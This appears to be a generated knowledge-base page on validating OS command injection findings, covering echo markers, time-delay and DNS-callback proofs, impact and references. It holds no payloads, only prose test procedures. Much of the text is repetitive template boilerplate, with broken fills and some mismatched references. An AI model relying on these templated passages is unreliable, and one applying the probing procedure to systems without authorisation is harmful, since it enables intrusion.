Derived from cmd.validation.outbound-callback-with-baseline-control-confirms-execution, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (cmd.validation.outbound-callback-with-baseline-control-confirms-execution) states the full boundary.

**To decide this case, observe: How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from cmd.fp_rule.escapeshellcmd_is_not_a_substitute_for_argument_escaping, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (cmd.fp_rule.escapeshellcmd_is_not_a_substitute_for_argument_escaping) states the full boundary.

**Blind command injection is proved by a command that produces no response output but causes a measurable time delay or DNS callback from the server.**

Mechanism: blind command injection executes a command whose output is not returned, so a time delay or DNS callback from the server proves execution. Record the full request and response pair so the finding can be rechecked from the evidence alone. Compare the probe response against a baseline response for a legitimate caller. Boundary of the rule: if the probe response matches the baseline in every observable field, the described behaviour is not present on this target and the technique does not apply.

*Disproof:* Refuted when the injected command produces no delay, no callback, and the response is identical to the baseline.

**To decide this case, observe: How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from cmd.fp_rule.argv_passing_is_not_injection_even_when_the_argument_contains_shell_metacharacters, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (cmd.fp_rule.argv_passing_is_not_injection_even_when_the_argument_contains_shell_metacharacters) states the full boundary.

**To decide this case, observe: How to apply it in the field: treat this as the bypass it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from cmd.bypass.shell_true_or_shell_option_reopens_injection_in_an_otherwise_safe_call, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (cmd.bypass.shell_true_or_shell_option_reopens_injection_in_an_otherwise_safe_call) states the full boundary.

**To decide this case, observe: Mechanism: The convincing command-injection evidence is a request/response pair where an injected unique marker string comes back verbatim in the command output or in an out-of-band callback, which separates real execution from a blocked or merely reflected payload.**

Derived from cmd.validation.prove_execution_with_a_unique_marker_in_the_output_not_a_timeout, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (cmd.validation.prove_execution_with_a_unique_marker_in_the_output_not_a_timeout) states the full boundary.

**An in-band OS command injection exists when a shell metacharacter in a parameter causes an injected echo marker string to appear in the HTTP response body.**

The echo marker is the standard in-band confirmation that the injected command executed, because the separator chains it after the intended command. Test procedure: send a baseline request with a benign product identifier and record the response, then resend the same request with a command separator followed by an echo of a unique marker string inserted in the same parameter. Compare the response body for the marker and for the trailing original argument being executed as a command. Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred.

*Disproof:* Refuted when the marker string does not appear in the response and the trailing argument is not executed as a command, so the parameter is treated as data rather than shell syntax The distinguishing check is the presence of the unique echo marker in the response body for the probe request but not for the baseline request If that check shows the protected behaviour did not occur for the probe request, the claim does not hold for this endpoint.

## Impact

**OS command injection is a high/critical-impact flaw: it yields remote code execution with the application's privileges, full server compromise, and the ability to pivot, escalate, exfiltrate data, and maintain persistence.**

Executed with the privileges of the vulnerable process, injected commands can read configuration files containing credentials, establish reverse shells, download post-exploitation tools, move laterally across the internal network, encrypt data, or deploy persistent implants. If the process runs as root or another highly privileged account, the compromise is total. The server becomes a platform for further attacks: pivoting to internal systems and creating footholds that survive the original fix. Real-world impact is documented in widely exploited vulnerabilities: CVE-2019-25224 (WordPress Database Backup plugin via mysqldump, unauthenticated RCE), CVE-2024-3400 (PAN-OS GlobalProtect, unauthenticated RCE), CVE-2024-21887 (Ivanti Connect Secure, chained with authentication bypass), and CVE-2014-6271 (Shellshock, RCE via Bash environment handling).

*Disproof:* Command injection is not limited to disclosure of a single file or a trivially low-privilege account: it is a complete server compromise primitive when the process has elevated rights, and even limited-privilege executions chain into pivot, persistence, and data theft. Its severity is why PortSwigger rates it typically High and why it is also listed among the CWE top-25 rank 9 OS command injection weaknesses.

## Related Bug Classes

Not yet researched.

## References

- **attack.mitre.org** (taxonomy)
  - <https://attack.mitre.org/techniques/T1649/>
- **blackhillsinfosec.com** (writeup)
  - <https://www.blackhillsinfosec.com/os-command-injection-pain-gain>
- **cheatsheetseries.owasp.org** (docs)
  - <https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>
- **cloud.google.com** (advisory)
  - <https://cloud.google.com/blog/topics/threat-intelligence/defending-against-active-exploitation-of-citrix-netscaler-adc-and-gateway-appliances>
  - <https://cloud.google.com/blog/topics/threat-intelligence/staying-ahead-of-adversarial-ai-through-agentic-source-code-review>
  - <https://cloud.google.com/blog/topics/threat-intelligence/vulnerability-discovery-and-exploitation-trends-in-the-ai-era>
- **community.owasp.org** (industry_guidance)
  - <https://community.owasp.org/attacks/Command_Injection>
- **cwe.mitre.org** (taxonomy)
  - <https://cwe.mitre.org/data/definitions/78.html>
  - <https://cwe.mitre.org/data/definitions/88.html>
  - <https://cwe.mitre.org/data/definitions/89.html>
- **docs.python.org** (writeup)
  - <https://docs.python.org/3/library/subprocess.html>
- **elastic.co** (research)
  - <https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections>
- **nccgroup.com** (research)
  - <https://www.nccgroup.com/research/defending-your-directory-an-expert-guide-to-fortifying-active-directory-certificate-services-adcs-against-exploitation/>
- **nodejs.org** (writeup)
  - <https://nodejs.org/api/child_process.html>
- **owasp.org** (standard)
  - <https://owasp.org/www-community/attacks/Command_Injection>
- **php.net** (writeup)
  - <https://www.php.net/manual/en/function.escapeshellarg.php>
- **portswigger.net** (documentation)
  - <https://portswigger.net/kb/issues/00100100_os-command-injection>
  - <https://portswigger.net/research/bypassing-wafs-with-the-phantom-version-cookie>
  - <https://portswigger.net/web-security/os-command-injection>
  - <https://portswigger.net/web-security/sql-injection>
- **secra.es** (security_blog)
  - <https://secra.es/en/blog/os-command-injection>
- **securelist.com** (research)
  - <https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/>
- **trustedsec.com** (writeup)
  - <https://trustedsec.com/blog/most-reported-web-findings-of-2023>
- **windowsforum.com** (research)
  - <https://windowsforum.com/news/new-vitogate-300-cves-os-command-injection-and-admin-ui-bypass.381908/>
- **yeswehack.com** (bug_bounty_guide)
  - <https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-os-command-injection>

Every item above is gated on >= 2 distinct publisher hosts (`wks/quality.py`, rule R1). Publisher diversity, not citation count, is what makes these corroborated.
